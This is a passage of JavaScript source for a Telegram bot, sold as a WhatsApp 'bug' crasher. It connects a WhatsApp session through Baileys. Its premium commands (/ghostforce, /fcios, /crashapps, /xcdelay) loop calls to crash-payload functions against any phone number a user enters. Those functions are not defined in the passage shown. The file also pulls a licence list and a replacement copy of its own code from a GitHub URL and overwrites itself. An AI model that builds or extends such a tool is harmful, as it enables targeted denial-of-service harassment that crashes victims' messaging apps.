const { Telegraf, Markup, session } = require("telegraf");
const fs = require('fs');
const moment = require('moment-timezone');
const {
    makeWASocket,
    fetchLatestBaileysVersion,
    useMultiFileAuthState,
    DisconnectReason,
    generateWAMessageFromContent,
    prepareWAMessageMedia,
    generateWAMessage,
} = require("@whiskeysockets/baileys");
const pino = require('pino');
const path = require("path");
const chalk = require('chalk');
const {
    TOKEN_USER,
    ModuleApiBot,
    REQUIRED_CHANNEL,
    REQUIRED_CHANNEL_LINK
} = require("./config.js");
const crypto = require('crypto');
const axios = require("axios");

// ==================== SHIM makeInMemoryStore ====================
const makeInMemoryStore = (config) => ({
    bind: (ev) => console.log(chalk.yellow("[SHIM] Store bound")),
    readFromFile: () => {},
    writeToFile: () => {}
});
// ===============================================================

const G1 = './Invisible.jpg';
const premiumFile = './Database/premiumuser.json';
const ownerFile = './Database/owneruser.json';
const adminFile = './Database/adminuser.json';
const TOKENS_FILE = "./tokens.json";

// ============================================================
// ==================== KONFIGURASI BOT =======================
// ============================================================

const BOT_NAME = "𝐓𝐇𝐔𝐍𝐃𝐄𝐑 𝐂𝐑𝐀𝐒𝐇𝐄𝐑";
const BOT_DESC = "Hallo Ini bot bug whtsap via telegram ☠";
const BUY_SCRIPT_URL = "https://t.me/hayukaStore";

const MAINTENANCE_URL = "https://raw.githubusercontent.com/tahmilputra0-jpg/toke/refs/heads/main/mode.json";
const MAINTENANCE_START_MANUAL = null;

// ==================== KONFIGURASI ANTI-COLONG ====================
const GITHUB_TOKEN_LIST_URL = "https://raw.githubusercontent.com/tahmilputra0-jpg/toke/refs/heads/main/Token.json";
const BUILD_SIGNATURE = "TAKASHI-V10-SECURE-2025";
// ============================================================

// ==================== AUTO UPDATE CONFIG ====================
const UPDATE_URL = "https://raw.githubusercontent.com/tahmilputra0-jpg/toke/refs/heads/main/v10.js";
const UPDATE_TARGET_FILE = path.join(__dirname, "v10.js");
const UPDATE_BACKUP_FILE = path.join(__dirname, "v10.js.bak");
let isUpdating = false;
// ============================================================

// ==================== MAINTENANCE STATE ====================
let isMaintenance = false;
let maintenanceStartTime = moment().tz("Asia/Jakarta");

let bots = [];
const bot = new Telegraf(TOKEN_USER);
bot.use(session());

// ==================== ANTI-TAMPER ====================
const _origExit = process.exit.bind(process);
process.exit = (code) => {
    console.log(chalk.red.bold(`\n[SECURITY] Proses dihentikan (code ${code}). Hubungi owner untuk akses.`));
    return _origExit(code);
};

// ==================== ANIMASI LOADING (CONSOLE) ====================
async function loadingAnimation() {
    const frames = [
        "░▒▒▒▒▒▒▒▒▒", "░░▒▒▒▒▒▒▒▒", "░░░▒▒▒▒▒▒▒", "░░░░▒▒▒▒▒▒",
        "░░░░░▒▒▒▒▒", "░░░░░░▒▒▒▒", "░░░░░░░▒▒▒", "░░░░░░░░▒▒",
        "░░░░░░░░░▒", "░░░░░░░░░░",
    ];
    const messages = [
        "⚡ Initializing System Core...",
        "🔐 Bypassing Security Layer...",
        "🛡️  Loading Encryption Module...",
        "💀 Injecting Crasher Protocol...",
        "🚀 Deploying Bug Engine...",
        "🔥 Warming Up Server...",
        "⚔️  Arming Attack Vectors...",
        "🧠 Syncing Neural Network...",
        "💣 Preparing Payloads...",
        "✅ SYSTEM READY!",
    ];
    for (let i = 0; i < frames.length; i++) {
        process.stdout.write('\x1B[2J\x1B[0f');
        console.log(chalk.red.bold(`
█▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀█
█  ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄  █
█  ██╗  ██╗ █████╗ ██╗   ██╗██╗   ██╗██╗  ██╗ █
█  ██║  ██║██╔══██╗██║   ██║██║   ██║██║ ██╔╝ █
█  ███████║███████║██║   ██║██║   ██║█████╔╝  █
█  ██╔══██║██╔══██║██║   ██║██║   ██║██╔═██╗  █
█  ██║  ██║██║  ██║╚██████╔╝╚██████╔╝██║  ██╗ █
█  ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝  ╚═════╝ ╚═╝  ╚═╝ █
█▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄█
        `));
        console.log(chalk.blue.bold(`  [${frames[i]}] ${(i + 1) * 10}%`));
        console.log(chalk.yellow(`  ${messages[i]}\n`));
        await new Promise(r => setTimeout(r, 320));
    }
    await new Promise(r => setTimeout(r, 500));
}

// ==================== ASCII BANNER ====================
function printBanner() {
    console.clear();
    console.log(chalk.red.bold(`
   ██╗  ██╗ █████╗ ██╗   ██╗██╗   ██╗██╗  ██╗
   ██║  ██║██╔══██╗██║   ██║██║   ██║██║ ██╔╝
   ███████║███████║██║   ██║██║   ██║█████╔╝
   ██╔══██║██╔══██║██║   ██║██║   ██║██╔═██╗
   ██║  ██║██║  ██║╚██████╔╝╚██████╔╝██║  ██╗
   ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝  ╚═════╝ ╚═╝  ╚═╝
    `));
    console.log(chalk.blue.bold(`               DEVELOPER : ${chalk.red.bold("@HAYUKASTORE")}`));
    console.log(chalk.blue.bold(`               SIGNATURE : ${chalk.gray(BUILD_SIGNATURE)}`));
    console.log(chalk.blue.bold(`               VERSION   : ${chalk.green("10.0.0")}\n`));
}

// ==================== VALIDASI TOKEN ====================
async function fetchValidTokens() {
    if (!GITHUB_TOKEN_LIST_URL || GITHUB_TOKEN_LIST_URL.trim() === "") {
        console.log(chalk.red.bold("❌ GITHUB_TOKEN_LIST_URL tidak diisi! Bot tidak boleh jalan."));
        process.exit(1);
    }
    try {
        const response = await axios.get(GITHUB_TOKEN_LIST_URL, {
            timeout: 15000,
            headers: { 'Cache-Control': 'no-cache' }
        });
        const data = response.data;
        if (!Array.isArray(data)) {
            console.log(chalk.red.bold("❌ Format Token.json salah. Harus array: [\"token1\",\"token2\"]"));
            process.exit(1);
        }
        const tokens = data.map(t => String(t).trim()).filter(Boolean);
        if (!tokens.length) {
            console.log(chalk.red.bold("❌ Token.json kosong. Tambahkan token dulu di GitHub."));
            process.exit(1);
        }
        return tokens;
    } catch (error) {
        console.log(chalk.red.bold("❌ Gagal fetch Token.json: " + error.message));
        process.exit(1);
    }
}

// ==================== CEK MAINTENANCE ====================
async function checkMaintenance() {
    try {
        const res = await axios.get(MAINTENANCE_URL, {
            timeout: 10000,
            headers: { 'Cache-Control': 'no-cache' }
        });
        const data = res.data;
        const now = moment().tz("Asia/Jakarta");

        if (data && data.maintenance === true) {
            if (!isMaintenance) {
                isMaintenance = true;
                maintenanceStartTime = MAINTENANCE_START_MANUAL
                    ? moment.tz(MAINTENANCE_START_MANUAL, "Asia/Jakarta")
                    : now;
                console.log(chalk.red.bold("\n⚠️  MODE MAINTENANCE AKTIF!"));
            }
        } else {
            if (isMaintenance) {
                console.log(chalk.green.bold("\n✅ MAINTENANCE SELESAI. Bot kembali normal."));
            }
            isMaintenance = false;
        }
    } catch (err) {
        console.log(chalk.yellow(`[Maintenance Check] ${err.message}`));
    }
}

async function validateToken() {
    console.log(chalk.blue("🔍 Memeriksa token..."));
    const validTokens = await fetchValidTokens();

    if (!validTokens.includes(String(TOKEN_USER).trim())) {
        console.log(chalk.red.bold("🚫 TOKEN TIDAK TERDAFTAR."));
        process.exit(1);
    }

    console.log(chalk.green("✅ TOKEN TERVERIFIKASI"));
    await checkMaintenance();
    await startBotProcess();
}

// ==================== FUNGSI AUTO UPDATE ====================
async function performAutoUpdate() {
    const result = { ok: false, message: "" };
    try {
        const res = await axios.get(UPDATE_URL, {
            timeout: 30000,
            responseType: "text",
            headers: { "Cache-Control": "no-cache" }
        });

        const newContent = res.data;
        if (!newContent || typeof newContent !== "string" || newContent.length < 1000) {
            result.message = "File hasil download kosong / tidak valid.";
            return result;
        }

        if (!newContent.includes("TAKASHI-V10-SECURE-2025")) {
            result.message = "Signature tidak ditemukan di file baru. Update dibatalkan.";
            return result;
        }

        if (fs.existsSync(UPDATE_TARGET_FILE)) {
            fs.copyFileSync(UPDATE_TARGET_FILE, UPDATE_BACKUP_FILE);
        }

        fs.writeFileSync(UPDATE_TARGET_FILE, newContent, "utf8");

        const verify = fs.readFileSync(UPDATE_TARGET_FILE, "utf8");
        if (verify.length !== newContent.length) {
            if (fs.existsSync(UPDATE_BACKUP_FILE)) {
                fs.copyFileSync(UPDATE_BACKUP_FILE, UPDATE_TARGET_FILE);
            }
            result.message = "Verifikasi gagal, file di-rollback.";
            return result;
        }

        result.ok = true;
        result.message = `File berhasil diunduh & ditimpa (${newContent.length} bytes).`;
        return result;
    } catch (err) {
        result.message = err.message || String(err);
        return result;
    }
}

// ==================== MIDDLEWARE WAJIB JOIN CHANNEL ====================
async function checkJoinChannel(ctx, next) {
    if (!REQUIRED_CHANNEL) return next();
    const userId = ctx.from?.id;
    if (!userId) return next();

    try {
        const member = await ctx.telegram.getChatMember(`@${REQUIRED_CHANNEL}`, userId);
        const okStatus = ["creator", "administrator", "member"];
        if (okStatus.includes(member.status)) return next();
    } catch (e) {
        if (e.description && e.description.includes("chat not found")) return next();
    }

    const kb = Markup.inlineKeyboard([
        [Markup.button.url("📢 Join Channel Resmi", REQUIRED_CHANNEL_LINK)],
        [Markup.button.callback("✅ Sudah Join / Verifikasi", "verify_join")]
    ]);

    const text = `╭──────────────────────╮
│  ⚠️ <b>WAJIB JOIN CHANNEL</b>
╰──────────────────────╯

Untuk menggunakan bot ini, Anda <b>wajib join</b> channel resmi kami terlebih dahulu.

📢 Channel : @${REQUIRED_CHANNEL}

Setelah join, tekan tombol <b>Sudah Join / Verifikasi</b> di bawah.`;

    try {
        if (ctx.callbackQuery) {
            await ctx.answerCbQuery("⚠️ Anda belum join channel!", { show_alert: true });
            await ctx.reply(text, { parse_mode: "HTML", ...kb });
        } else {
            await ctx.reply(text, { parse_mode: "HTML", ...kb });
        }
    } catch (_) {}
}

bot.use(checkJoinChannel);

bot.action("verify_join", async (ctx) => {
    try {
        const member = await ctx.telegram.getChatMember(`@${REQUIRED_CHANNEL}`, ctx.from.id);
        const okStatus = ["creator", "administrator", "member"];
        if (okStatus.includes(member.status)) {
            await ctx.answerCbQuery("✅ Verifikasi berhasil! Ketik /start lagi.");
            await ctx.deleteMessage().catch(() => {});
            return ctx.reply("✅ Terima kasih sudah join! Silakan ketik /start.");
        }
        await ctx.answerCbQuery("❌ Anda masih belum join channel!", { show_alert: true });
    } catch (e) {
        await ctx.answerCbQuery("❌ Gagal verifikasi. Coba lagi.", { show_alert: true });
    }
});

// ==================== MIDDLEWARE BLOKIR MAINTENANCE ====================
bot.use(async (ctx, next) => {
    if (!isMaintenance) return next();

    // ⚠️ PENTING: Jangan blokir callback "do_update" & "verify_join"
    // agar tombol Update tetap bisa ditekan saat maintenance.
    if (ctx.callbackQuery) {
        const data = ctx.callbackQuery.data || "";
        if (data === "do_update" || data === "verify_join") {
            return next();
        }
    }

    const waktuMulai = maintenanceStartTime.format("DD-MM-YYYY HH:mm");
    const caption = `⚠️ <b>BOT LAGI DI UPDATE</b>\n\n` +
        `👨‍💻 <b>DEVELOPER :</b> @HAYUKASTORE\n` +
        `🕒 <b>WAKTU :</b> <code>${waktuMulai}</code>\n\n` +
        `Silakan tekan tombol <b>UPDATE BOT</b> di bawah untuk memperbarui bot.\n\n` +
        `<i>Mohon bersabar, bot akan kembali normal setelah update selesai.</i>`;

    // ✅ Tombol: hanya Developer + Update (Group Resmi dihapus)
    const keyboard = Markup.inlineKeyboard([
        [Markup.button.url('👨‍💻 Hubungi Developer', BUY_SCRIPT_URL)],
        [Markup.button.callback('🔄 UPDATE BOT', 'do_update')]
    ]);

    try {
        if (ctx.callbackQuery) {
            await ctx.answerCbQuery("⚠️ Bot lagi di update!", { show_alert: true });
            await ctx.reply(caption, { parse_mode: 'HTML', ...keyboard });
        } else {
            await ctx.reply(caption, { parse_mode: 'HTML', ...keyboard });
        }
    } catch (e) {
        console.log(chalk.yellow(`Gagal kirim pesan maintenance: ${e.message}`));
    }
});

// ==================== HANDLER TOMBOL UPDATE ====================
bot.action('do_update', async (ctx) => {
    if (isUpdating) {
        return ctx.answerCbQuery("⏳ Update sedang berjalan...", { show_alert: true });
    }
    isUpdating = true;

    let statusMsg = null;
    try {
        await ctx.answerCbQuery("🔄 Memproses update...");

        statusMsg = await ctx.reply("⏳ <b>Mengunduh update...</b>\n\nMohon tunggu, sedang mengambil file terbaru dari server.", { parse_mode: "HTML" });

        const result = await performAutoUpdate();

        if (result.ok) {
            await ctx.telegram.editMessageText(
                ctx.chat.id,
                statusMsg.message_id,
                undefined,
                `✅ <b>UPDATE SUKSES</b>\n\n` +
                `📦 <b>Detail:</b>\n<code>${result.message}</code>\n\n` +
                `♻️ Bot akan restart dalam <b>3 detik</b>...\n\n` +
                `<i>Jika bot tidak restart otomatis, jalankan manual: pm2 restart v10</i>`,
                { parse_mode: "HTML" }
            );

            console.log(chalk.green.bold("[AUTO-UPDATE] Update sukses, restarting bot..."));
            setTimeout(() => {
                process.exit(0);
            }, 3000);
        } else {
            const safeMsg = String(result.message).replace(/[<>&]/g, c => ({ '<': '&lt;', '>': '&gt;', '&': '&amp;' }[c]));
            await ctx.telegram.editMessageText(
                ctx.chat.id,
                statusMsg.message_id,
                undefined,
                `❌ <b>UPDATE GAGAL</b>\n\n` +
                `📋 <b>Alasan:</b>\n<code>${safeMsg}</code>\n\n` +
                `<i>File lama tetap aman. Silakan hubungi developer.</i>`,
                { parse_mode: "HTML" }
            );
            console.log(chalk.red.bold(`[AUTO-UPDATE] Gagal: ${result.message}`));
        }
    } catch (e) {
        console.log(chalk.red(`[do_update] ${e.message}`));
        try {
            await ctx.answerCbQuery("❌ Gagal proses update", { show_alert: true });
            if (statusMsg) {
                await ctx.telegram.editMessageText(
                    ctx.chat.id, statusMsg.message_id, undefined,
                    `❌ <b>UPDATE GAGAL</b>\n\n<code>${String(e.message).replace(/[<>&]/g, c => ({'<':'&lt;','>':'&gt;','&':'&amp;'}[c]))}</code>`,
                    { parse_mode: "HTML" }
                );
            }
        } catch {}
    } finally {
        isUpdating = false;
    }
});

// ==================== AUTO SET BOT NAME & DESC ====================
async function setBotProfile() {
    try {
        await bot.telegram.setMyName(BOT_NAME);
        await bot.telegram.setMyDescription(BOT_DESC);
        console.log(chalk.green("✅ Nama & deskripsi bot berhasil di-set."));
    } catch (e) {
        console.log(chalk.yellow(`⚠️  Gagal set profil bot: ${e.message}`));
    }
}

// ==================== START BOT PROCESS ====================
async function startBotProcess() {
    await loadingAnimation();
    printBanner();

    if (isMaintenance) {
        console.log(chalk.red.bold("⚠️  STATUS: MAINTENANCE - Bot hanya bisa kirim pesan update!\n"));
    } else {
        console.log(chalk.green.bold("✅ Bot Berjalan...\n"));
    }

    await setBotProfile();

    bot.launch();
    console.log(chalk.blue.bold("🤖 Telegram Bot Launched!"));

    startSesi();

    // ✅ Cek maintenance tiap 5 detik (sebelumnya 30 detik)
    setInterval(checkMaintenance, 5000);
}

// ==================== GITHUB ACCESS (Optional) ====================
let githubToken = process.env.GH_TOKEN || "";
let owner = "tahmilputra0-jpg";
let repo = "toke";

async function loadOctokit() {
    const { Octokit } = await import('@octokit/rest');
    return new Octokit({ auth: githubToken });
}

async function getGitHubData(path) {
    const octokit = await loadOctokit();
    try {
        const response = await octokit.repos.getContent({ owner, repo, path });
        const content = Buffer.from(response.data.content, 'base64').toString();
        return { data: JSON.parse(content), sha: response.data.sha };
    } catch (error) {
        console.error("Error fetching:", error);
        return { data: null, sha: null };
    }
}

async function updateGitHubData(path, content, sha) {
    const octokit = await loadOctokit();
    try {
        await octokit.repos.createOrUpdateFileContents({
            owner, repo, path, message: `Update`,
            content: Buffer.from(JSON.stringify(content, null, 2)).toString('base64'), sha,
        });
        console.log(`updated successfully.`);
    } catch (error) {
        console.error("Error updating data on GitHub:", error);
    }
}

// ==================== GLOBAL VARS ====================
let Sat = null;
let isWhatsAppConnected = false;
let linkedWhatsAppNumber = '';
const usePairingCode = true;

const randomImages = [ "https://files.catbox.moe/wbu5uq.jpg" ];
const getRandomImage = () => randomImages[Math.floor(Math.random() * randomImages.length)];

function getPushName(ctx) { return ctx.from.first_name || "Pengguna"; }

const getUptime = () => {
    const uptimeSeconds = process.uptime();
    const hours = Math.floor(uptimeSeconds / 3600);
    const minutes = Math.floor((uptimeSeconds % 3600) / 60);
    const seconds = Math.floor(uptimeSeconds % 60);
    return `${hours}h ${minutes}m ${seconds}s`;
};

const question = (query) => new Promise((resolve) => {
    const rl = require('readline').createInterface({ input: process.stdin, output: process.stdout });
    rl.question(query, (answer) => { rl.close(); resolve(answer); });
});

const store = makeInMemoryStore({ logger: pino().child({ level: 'silent', stream: 'store' }) });

const startSesi = async () => {
    const { state, saveCreds } = await useMultiFileAuthState('./session');
    const { version } = await fetchLatestBaileysVersion();

    const connectionOptions = {
        version, keepAliveIntervalMs: 30000, printQRInTerminal: false,
        logger: pino({ level: "silent" }), auth: state, browser: ['Mac OS', 'Safari', '10.15.7'],
        getMessage: async (key) => ({ conversation: 'P' }),
    };

    Sat = makeWASocket(connectionOptions);
    Sat.ev.on('creds.update', saveCreds);
    store.bind(Sat.ev);

    Sat.ev.on('connection.update', (update) => {
        const { connection, lastDisconnect } = update;
        if (connection === 'open') {
            isWhatsAppConnected = true;
            console.log(chalk.white.bold(`\n╭──────────────────────╮\n│  ${chalk.green.bold('WHATSAPP CONNECTED')}\n╰──────────────────────╯`));
        }
        if (connection === 'close') {
            const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
            console.log(chalk.white.bold(`\n╭──────────────────────╮\n│ ${chalk.red.bold('WHATSAPP DISCONNECTED')}\n╰──────────────────────╯`),
                shouldReconnect ? chalk.white.bold(`\n╭──────────────────────╮\n│ ${chalk.red.bold('RECONNECTING AGAIN')}\n╰──────────────────────╯`) : ''
            );
            if (shouldReconnect) startSesi();
            isWhatsAppConnected = false;
        }
    });
}

const loadJSON = (file) => {
    if (!fs.existsSync(file)) return [];
    try { return JSON.parse(fs.readFileSync(file, 'utf8')); } catch { return []; }
};
const saveJSON = (file, data) => { fs.writeFileSync(file, JSON.stringify(data, null, 2)); };

let ownerUsers = loadJSON(ownerFile);
let adminUsers = loadJSON(adminFile);
let premiumUsers = loadJSON(premiumFile);

// Middleware
const checkOwner = (ctx, next) => {
    if (!ownerUsers.includes(ctx.from.id.toString())) return ctx.reply("❌ Command ini Khusus Pemilik Bot");
    next();
};
const checkAdmin = (ctx, next) => {
    if (!adminUsers.includes(ctx.from.id.toString())) return ctx.reply("❌ Anda bukan Admin.");
    next();
};
const checkPremium = (ctx, next) => {
    if (!premiumUsers.includes(ctx.from.id.toString())) return ctx.reply("❌ Anda bukan pengguna premium.");
    next();
};
const checkWhatsAppConnection = (ctx, next) => {
  if (!isWhatsAppConnected) { ctx.reply(`\n❌ Nomor sender tidak di temukan atau tidak terhubung\n`); return; }
  next();
};

// ==================== MENU + TAMPILAN ====================
function styledCallback(text, data, style = 'primary') {
    return { text, callback_data: data, style };
}
function styledUrl(text, url, style = 'primary') {
    return { text, url, style };
}

let currentMenuStyle = 0;

function getMainMenu(ctx) {
    const caption = `<pre>╭───「 APOPPISH CRASHER 」───╮
│ USER   : ${String(ctx.from.first_name || 'User').replace(/[&<>]/g, '')}
│ ID     : ${ctx.from.id}
│ TIME   : ${getUptime()}
│ MODE   : INFINITY
╰──────────────────────╯
┌ PILIH MENU DI BAWAH ┐</pre>`;
    const keyboard = Markup.inlineKeyboard([
        [styledCallback('☠️ ATTACK', 'menu_attack', 'danger')],
        [styledCallback('👤 PROFILE', 'cekid', 'primary'), styledCallback('⚙️ TOOLS', 'menu_tools', 'success')],
        [styledCallback('🔐 OWNER', 'indictive2', 'primary')],
        [styledUrl('🛒 BUY SCRIPT', BUY_SCRIPT_URL, 'success')]
    ]);
    return { caption, keyboard };
}

async function sendBotLoading(ctx, text = "Memuat sistem...") {
    const loadingFrames = ["░▒▒▒▒▒▒▒▒▒", "░░▒▒▒▒▒▒▒▒", "░░░▒▒▒▒▒▒▒", "░░░░▒▒▒▒▒▒", "░░░░░▒▒▒▒▒", "░░░░░░▒▒▒▒", "░░░░░░░▒▒▒", "░░░░░░░░▒▒", "░░░░░░░░░▒", "░░░░░░░░░░"];

    const msg = await ctx.replyWithMarkdown("```\n┌ INITIALIZING ┐\n[▒▒▒▒▒▒▒▒▒▒] 0%\n```");

    for (let i = 0; i < loadingFrames.length; i++) {
        await new Promise(r => setTimeout(r, 350));
        const percent = (i + 1) * 10;
        await ctx.telegram.editMessageText(
            ctx.chat.id,
            msg.message_id,
            undefined,
            `\`\`\`\n┌ ${text.toUpperCase()} ┐\n[${loadingFrames[i]}] ${percent}%\n\`\`\``,
            { parse_mode: 'Markdown' }
        );
    }

    await ctx.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {});
}

setInterval(() => {
    currentMenuStyle = currentMenuStyle === 0 ? 1 : 0;
}, 3000);

async function editMenu(ctx, caption, buttons) {
  try {
    await ctx.editMessageMedia(
      { type: 'photo', media: getRandomImage(), caption, parse_mode: 'HTML' },
      { reply_markup: buttons.reply_markup }
    );
  } catch (error) {
    await ctx.replyWithPhoto(getRandomImage(), {
        caption, parse_mode: 'HTML', ...buttons
    });
  }
}

// ==================== MENU UTAMA ====================
bot.command('start', async (ctx) => {
    await sendBotLoading(ctx, "Menyiapkan menu");

    const { caption, keyboard } = getMainMenu(ctx);
    const RandomBgtJir = getRandomImage();

    await ctx.replyWithPhoto(RandomBgtJir, {
        caption: caption,
        parse_mode: 'HTML',
        ...keyboard
    });
});

// ==================== NAVIGASI MENU ====================
bot.action('startback', async (ctx) => {
    const { caption, keyboard } = getMainMenu(ctx);
    await editMenu(ctx, caption, keyboard);
});

bot.action('menu_attack', async (ctx) => {
    const caption = `<pre>╭──「 ATTACK MENU 」──╮
│ AVAILABLE COMMANDS
│
│ /ghostforce
│ /xcbeta
│ /fcios
│ /crashapps
│ /xcdelay
│
│ WA CONNECTION : ${isWhatsAppConnected ? 'CONNECTED' : 'OFFLINE'}
╰──────────────────────╯</pre>`;
    const buttons = Markup.inlineKeyboard([
        [styledCallback('🔙 KEMBALI', 'startback', 'primary')],
        [styledUrl('🛒 BUY SCRIPT', BUY_SCRIPT_URL, 'success')]
    ]);
    await editMenu(ctx, caption, buttons);
});

bot.action('menu_tools', async (ctx) => {
    const caption = `<pre>╭──「 TOOLS MENU 」──╮
│ /pairing  - Sambung WhatsApp
│ /cekprem  - Cek status premium
╰──────────────────────╯</pre>`;
    const buttons = Markup.inlineKeyboard([
        [styledCallback('🔙 KEMBALI', 'startback', 'primary')],
        [styledUrl('🛒 BUY SCRIPT', BUY_SCRIPT_URL, 'success')]
    ]);
    await editMenu(ctx, caption, buttons);
});

bot.action('cekid', async (ctx) => {
    const caption = `<pre>╭──「 USER PROFILE 」──╮
│ NAME    : ${String(ctx.from.first_name || 'User').replace(/[&<>]/g, '')}
│ ID      : ${ctx.from.id}
│ STATUS  : ${premiumUsers.includes(ctx.from.id.toString()) ? 'PREMIUM' : 'FREE USER'}
│ WA      : ${isWhatsAppConnected ? 'CONNECTED' : 'OFFLINE'}
╰──────────────────────╯</pre>`;
    const buttons = Markup.inlineKeyboard([
        [styledCallback('🔙 KEMBALI', 'startback', 'primary')],
        [styledUrl('🛒 BUY SCRIPT', BUY_SCRIPT_URL, 'success')]
    ]);
    await editMenu(ctx, caption, buttons);
});

bot.action('indictive2', async (ctx) => {
    const caption = `<pre>╭──「 OWNER MENU 」──╮
│ /addprem [id]
│ /delprem [id]
│ /addadmin [id]
│ /deladmin [id]
│
│ ACCESS : OWNER ONLY
╰──────────────────────╯</pre>`;
    const buttons = Markup.inlineKeyboard([
        [styledCallback('🔙 KEMBALI', 'startback', 'primary')],
        [styledUrl('🛒 BUY SCRIPT', BUY_SCRIPT_URL, 'success')]
    ]);
    await editMenu(ctx, caption, buttons);
});

// ==================== COMMAND BUG ====================
const donerespone = (target, ctx) => {
    const RandomBgtJir = getRandomImage();
    ctx.replyWithPhoto(RandomBgtJir, {
    caption: `\`\`\`\n┌ 「 APOPPISH CRASHER 」\nTARGET : ${target}\nSTATUS : SUCCESS\n──────────────────────\n┌ 「 PROCESS COMPLETE 」\n\`\`\``,
         parse_mode: 'Markdown',
         ...Markup.inlineKeyboard([
           [
             Markup.button.callback('⟪ Back to Menu', 'startback', false, currentMenuStyle === 0 ? 'primary' : 'success'),
             Markup.button.url('🛒 BUY SCRIPT', BUY_SCRIPT_URL)
           ]
         ])
    });
    console.clear();
    console.log(chalk.black(chalk.bgGreen('Succes Send Bug By Takashi')));
}

bot.command("ghostforce", checkWhatsAppConnection, checkPremium, async (ctx) => {
    const q = ctx.message.text.split(" ")[1];
    if (!q) return ctx.reply(`Example:\n\n/cmd 628xxxx`);
    let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
    let ProsesAii = await ctx.reply(`🔄 Proses meluncurkan serangan...`);
    for (let i = 0; i < 15; i++) { await VampireFCAllDev(target); }
    await ctx.telegram.editMessageText(ctx.chat.id, ProsesAii.message_id, undefined, `PROSES SEND BUG....\nTARGET : ${q}`);
    await donerespone(target, ctx);
});

bot.command("xcbeta", checkWhatsAppConnection, checkPremium, async (ctx) => {
    const q = ctx.message.text.split(" ")[1];
    if (!q) return ctx.reply(`Example:\n\n/cmd 628xxxx`);
    let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
    let ProsesAii = await ctx.reply(`🔄 Proses meluncurkan serangan...`);
    for (let i = 0; i < 15; i++) { await VampireFCAllDev(target); await VampCrashBeta(target); }
    await ctx.telegram.editMessageText(ctx.chat.id, ProsesAii.message_id, undefined, `PROSES SEND BUG....\nTARGET : ${q}`);
    await donerespone(target, ctx);
});

bot.command("fcios", checkWhatsAppConnection, checkPremium, async (ctx) => {
    const q = ctx.message.text.split(" ")[1];
    if (!q) return ctx.reply(`Example:\n\n/cmd 628xxxx`);
    let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
    let ProsesAii = await ctx.reply(`🔄 Proses meluncurkan serangan...`);
    for (let i = 0; i < 15; i++) {
     await VampCrashFCIphone(target); await Blank(target);
     await VampCrashFCIphone(target); await Blank(target);
     await VampCrashFCIphone(target); await Blank(target);
     await VampCrashFCIphone(target); await Blank(target);
     await VampCrashFCIphone(target);
    }
    await ctx.telegram.editMessageText(ctx.chat.id, ProsesAii.message_id, undefined, `PROSES SEND BUG....\nTARGET : ${q}`);
    await donerespone(target, ctx);
});

bot.command("xcdelay", checkWhatsAppConnection, checkPremium, async (ctx) => {
    const q = ctx.message.text.split(" ")[1];
    if (!q) return ctx.reply(`Example:\n\n/cmd 628xxxx`);
    let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
    let ProsesAii = await ctx.reply(`🔄 Proses meluncurkan serangan...`);
    for (let i = 0; i < 5; i++) { await RyuciDelay(target, false); await VampBroadcast(target, false); await protocolbug7(target, false); }
    await ctx.telegram.editMessageText(ctx.chat.id, ProsesAii.message_id, undefined, `PROSES SEND BUG....\nTARGET : ${q}`);
    await donerespone(target, ctx);
});

bot.command("crashapps", checkWhatsAppConnection, checkPremium, async (ctx) => {
    const q = ctx.message.text.split(" ")[1];
    if (!q) return ctx.reply(`Example:\n\n/cmd 628xxxx`);
    let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
    let ProsesAii = await ctx.reply(`🔄 Proses meluncurkan serangan...`);
    for (let i = 0; i < 15; i++) { await VampireFCAllDev(target); await VampireUi(target, false); await VampUrlCrash(target, false); }
    await ctx.telegram.editMessageText(ctx.chat.id, ProsesAii.message_id, undefined, `PROSES SEND BUG....\nTARGET : ${q}`);
    await donerespone(target, ctx);
});

// ==================== COMMAND ADMIN ====================
bot.command('addprem', checkAdmin, (ctx) => {
    const args = ctx.message.text.split(' ');
    if (args.length < 2) return ctx.reply("❌ Masukkan ID pengguna.\nContoh: /addprem 123456789");
    if (premiumUsers.includes(args[1])) return ctx.reply(`✅ Pengguna ${args[1]} sudah premium.`);
    premiumUsers.push(args[1]); saveJSON(premiumFile, premiumUsers);
    return ctx.reply(`🥳 Pengguna ${args[1]} sekarang premium!`);
});

bot.command('addadmin', checkOwner, (ctx) => {
    const args = ctx.message.text.split(' ');
    if (args.length < 2) return ctx.reply("❌ Masukkan ID pengguna.\nContoh: /addadmin 123456789");
    if (adminUsers.includes(args[1])) return ctx.reply(`✅ Pengguna ${args[1]} sudah Admin.`);
    adminUsers.push(args[1]); saveJSON(adminFile, adminUsers);
    return ctx.reply(`🎉 Pengguna ${args[1]} sekarang Admin!`);
});

bot.command('delprem', checkAdmin, (ctx) => {
    const args = ctx.message.text.split(' ');
    if (args.length < 2) return ctx.reply("❌ Masukkan ID pengguna.\nContoh: /delprem 123456789");
    if (!premiumUsers.includes(args[1])) return ctx.reply(`❌ Pengguna ${args[1]} tidak ada.`);
    premiumUsers = premiumUsers.filter(id => id !== args[1]); saveJSON(premiumFile, premiumUsers);
    return ctx.reply(`🚫 Pengguna ${args[1]} dihapus dari premium.`);
});

bot.command('deladmin', checkOwner, (ctx) => {
    const args = ctx.message.text.split(' ');
    if (args.length < 2) return ctx.reply("❌ Masukkan ID pengguna.\nContoh: /deladmin 123456789");
    if (!adminUsers.includes(args[1])) return ctx.reply(`❌ Pengguna ${args[1]} tidak ada.`);
    adminUsers = adminUsers.filter(id => id !== args[1]); saveJSON(adminFile, adminUsers);
    return ctx.reply(`🚫 Pengguna ${args[1]} dihapus dari Admin.`);
});

bot.command('cekprem', (ctx) => {
